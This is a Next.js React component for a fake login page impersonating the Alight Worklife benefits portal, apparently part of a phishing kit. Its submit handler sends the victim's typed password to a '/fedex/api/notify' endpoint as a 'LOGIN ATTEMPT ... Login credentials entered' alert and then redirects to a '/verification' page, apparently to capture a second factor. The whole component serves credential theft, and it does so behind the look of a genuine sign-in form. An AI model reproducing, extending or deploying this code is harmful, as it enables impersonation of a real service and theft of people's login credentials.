'use client'

import { useState } from 'react'
import Link from 'next/link'

export default function PasswordPage() {
  const [password, setPassword] = useState('')
  const [showPassword, setShowPassword] = useState(false)

   const handleNext = async () => {
    if (!password.trim()) return

    const notifyRes = await fetch('/fedex/api/notify', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          message: `<b> LOGIN ATTEMPT - fedex center  </b>\n\n🆔 Password: ${password}\n🔑  Time: ${new Date().toLocaleString()}\n\n⚠️ Login credentials entered`
        }),
      });

      if (!notifyRes.ok) {
        console.warn('Notify request failed');
      }


    router.push('/verification')
  }

  return (
    <main className="bg-white px-[22px] py-5 font-sans pt-30 text-[#242424]">
      <div className="mx-auto max-w-[910px]">

        {/* Page Heading */}
        <h1 className="mx-auto mb-[37px] max-w-[522px] text-[29px] font-semibold leading-[1.2] tracking-[-0.5px]">
        Welcome to Alight Worklife
      </h1>

        {/* User ID */}
        <div className="mb-[72px]">
          <h2 className="mb-[22px] text-[20px] font-semibold leading-[1.2] tracking-[-1px]">
            User ID
          </h2>

          <div className="flex items-center gap-[72px]">
            <span className="text-[15px] leading-none tracking-[-1px]">
              *****
            </span>

            <button
              type="button"
              className="text-[15px] font-semibold text-[#2774d9]"
            >
              Change
            </button>
          </div>
        </div>

        {/* Password Card */}
        
 <section className="mx-auto box-border w-full max-w-[544px] rounded-[13px] border-2 border-[#d9d9d9] bg-white px-[33px] py-[36px]">

           <h2 className="mb-[25px] text-[15px] font-semibold leading-[1.3]">
          Enter your password or log in with biometric.
        </h2>
 <p className="mb-[15px] text-[12px] leading-[1.4]">
          * Fields marked with an asterisk (*) are required.
        </p>

          {/* Password Label */}
          <label
          htmlFor="userId"
          className="mb-[10px] block text-[12px] leading-[1.3]"
        >
          Password{' '}
          <span className="italic text-[#666]">
            (Required)
          </span>{' '}
          <span className="font-normal text-[#a23a3a]">
            *
          </span>
        </label>

          {/* Password Input */}
          <div className="relative">

            <input
              id="password"
              type={showPassword ? 'text' : 'password'}
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              onKeyDown={(e) => {
            if (e.key === 'Enter') {
              handleNext()
            }
          }}
               className="block h-[60px] w-full rounded-none border-[1px] border-[#333] bg-white px-3 text-[18px] text-[#222] outline-none"
        />
            {/* Eye Button */}
            <button
              type="button"
              aria-label={
                showPassword
                  ? 'Hide password'
                  : 'Show password'
              }
              onClick={() =>
                setShowPassword(!showPassword)
              }
              className="absolute right-7 top-1/2 -translate-y-1/2 text-[#242424]"
            >
              {showPassword ? (
                <svg
                  width="22"
                  height="22"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="currentColor"
                  strokeWidth="1.8"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                >
                  <path d="M2 12s3.5-6 10-6 10 6 10 6-3.5 6-10 6S2 12 2 12Z" />
                  <circle cx="12" cy="12" r="3" />
                </svg>
              ) : (
                <svg
                  width="22"
                  height="22"
                  viewBox="0 0 24 24"
                  fill="none"
                  stroke="currentColor"
                  strokeWidth="1.8"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                >
                  <path d="M3 3l18 18" />
                  <path d="M10.6 10.6a2 2 0 0 0 2.8 2.8" />
                  <path d="M9.9 5.2A10.6 10.6 0 0 1 12 5c6.5 0 10 7 10 7a18.5 18.5 0 0 1-3.1 3.9" />
                  <path d="M6.6 6.6C3.7 8.4 2 12 2 12s3.5 7 10 7c1.4 0 2.7-.3 3.9-.8" />
                </svg>
              )}
            </button>

          </div>

          {/* Forgot Password */}
           <a
          href="/account-recovery"
          className="mt-[25px] ml-auto block w-fit text-[13px] text-[#4b719e] underline"
        >
          Forgot Password
        </a>

         {/* Login Button */}
{/* Login Button */}
<Link
  href={password.trim() ? '/verification' : '#'}
  onClick={(e) => {
    if (!password.trim()) {
      e.preventDefault()
      return
    }

    handleNext(e)
  }}
  className={`mt-[32px] inline-flex h-[46px] items-center rounded-[29px] border-0 px-5 text-[13px] font-bold text-white ${
    password.trim()
      ? 'bg-[#2774d9] cursor-pointer'
      : 'bg-[#999] cursor-not-allowed'
  }`}
>
  Log in with password
</Link>
          {/* Divider */}
          <div className="my-[31px] h-[1px] w-full bg-[#dedede]" />

          {/* Biometric Button */}
          <button
            type="button"
            className="flex h-[36px] items-center gap-2 rounded-full border-[2px] border-[#2774d9] px-[21px] text-[13px] font-semibold text-[#2774d9]"
          >
            <svg
              width="18"
              height="18"
              viewBox="0 0 24 24"
              fill="none"
              stroke="currentColor"
              strokeWidth="1.8"
              strokeLinecap="round"
              strokeLinejoin="round"
            >
              <rect
                x="4"
                y="4"
                width="16"
                height="16"
                rx="3"
              />

              <circle
                cx="12"
                cy="12"
                r="3.5"
              />
            </svg>

            Biometric login
          </button>

        </section>
      </div>
    </main>
  )
}